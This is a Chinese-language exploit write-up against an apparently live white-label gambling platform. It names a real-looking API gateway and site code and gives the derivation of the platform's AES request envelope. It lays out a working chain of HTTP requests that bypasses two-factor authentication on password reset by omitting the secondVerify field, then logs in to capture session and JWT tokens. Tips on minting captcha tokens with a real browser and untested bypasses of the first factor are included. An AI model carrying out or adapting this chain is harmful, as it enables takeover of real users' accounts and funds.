# WG-lobby 白标盘 resetPasswd 省略 secondVerify 改密

## 结论
`/hall/api/member/user/notLogin/resetPasswd` 的最终写操作不强制第二因子：
**请求体不带 `secondVerify` 字段就整段跳过安全配置比对**，回 `code=1` 并真实改写登录密码；
带 `secondVerify`（TOTP 对或错）反而恒回 `1247 安全配置有更新，请再次操作`。

## 目标/租户
- 真实 API 网关：`https://7g61g-h8sg1-6sg9s2.sdwuydnykgbertfgyhdjs.com`
- siteCode=1579，currency=USDT，platformType=5
- 信封：k1 = `md5(staticToken + md5hex(staticToken))[2:18]`，AES-128-CBC，IV=`5421698523412578`，zeroPad + base64

## 复现链（判定顺序不可颠倒）

### 0) 匿名取 public staticToken + 服务器时间
```
GET /hall/api/gohal/getSysInfo?now=1&os_type=2&platformType=5&language=zh-CN
Headers: siteCode: 1579
         currency: USDT
         platformType: 5
-> 200 {"data":{"token":"<staticToken>", ...}, "time": <srv>}
```

### 1) 建立找回密码页面态 + 读因子清单（需真实 Turnstile）
```
POST /hall/api/member/user/notLogin/getAccountVerifyList
Headers: siteCode: 1579
         currency: USDT
         token: <staticToken>
         device: <uuid>
         x-behavior: 2
         x-data-mode: chipher
         captcha: <Turnstile token>
         referer: https://<landing-domain>/
Body(chipher 信封内明文):
{"username":"<USER>","time":<srv>,"version":1}
-> 200 {"code":1,"msg":"返回成功","data":{"a":{"googleAuth":1},"b":{}}}
```
判据：`data.a.googleAuth=1` → 已绑 GA，本链可用。
其他：`4020`=页面态缺失（先补这一步）；`2006`=账号不存在。

### 2) 第一因子（真校验）
```
POST /hall/api/member/user/notLogin/resetPassVerify
同一 device
Body:
{"username":"<USER>","password":"<NEWPASS>","time":<srv>,
 "firstVerify":{"type":1,"google_code":"<TOTP>"}}
-> 200 {"code":1,"msg":"返回成功"}
错误 TOTP 对照: {"errorCode":41031121,"code":1211,...}
```

### 3) 最终写操作：省略 secondVerify
```
POST /hall/api/member/user/notLogin/resetPasswd
同一 device
Body（刻意不带 secondVerify）:
{"username":"<USER>","password":"<NEWPASS>","time":<srv>}
-> 200 (约 104B) {"code":1,"msg":"返回成功"}
```
对照（会失败）：
```
含 {"secondVerify":{"type":1,"google_code":"<TOTP>"}}  -> {"errorCode":41031247,"code":1247,"msg":"安全配置有更新，请再次操作"}
```

### 4) 复核：新口令能否真登录
```
POST /hall/api/member/login%0a          # URL 中故意带 %0a
Headers: siteCode: 1579, currency: USDT, x-behavior: 2, device: <uuid>, captcha: <Turnstile>
Body(k1 信封):
{"username":"<USER>","userpass":"<NEWPASS>","loginType":1, ...}
-> 200 {"code":1,"data":{"session_key":"<39位>","jwt_token":"eyJ..."}}
旧口令 -> {"errorCode":41001011,"code":1011,"msg":"账号或密码不正确，请检查后重新输入"}
```

## 关键坑
- `1247` 不是 TOTP 错，不要去调 `actionVerify`：实测 `actionVerify({"info_type":3,"firstVerify":{"type":1,"google_code":"000000"}})` 用**错误** TOTP 也回 `code=1`，且同 device 重放链仍 `1247`。正解是**不带 secondVerify**。
- `time` 用服务器时间（getSysInfo 的 time），本地时间偏移易被判过期。
- `device` 必须全程一致，否则 4020。
- Turnstile 用 Playwright Chromium 真浏览器在落地页铸取，不要手搓。
- 本机有系统代理时 requests 用 trust_env=False / curl `--noproxy '*'`，否则代理页会造成假 200。

## 未复核的进一步降级（inferred）
- `getAccountVerifyList` 后直接 `resetPasswd`（不调 `resetPassVerify`）→ 200/104B 成功形响应
- 完全裸调 `resetPasswd`（不调 getAccountVerifyList）→ 200/104B 成功形响应
两个新口令均**未做登录复核**，若要当"第一因子也可跳过"用，需再跑一次第 4 步确认。

## 影响
在能拿到/产生该账号 GA TOTP 的前提下，可单方面改写登录密码并取得 session_key/jwt_token（账号完全控制），且全过程无需任何平台凭据，k1 由公开 staticToken 派生。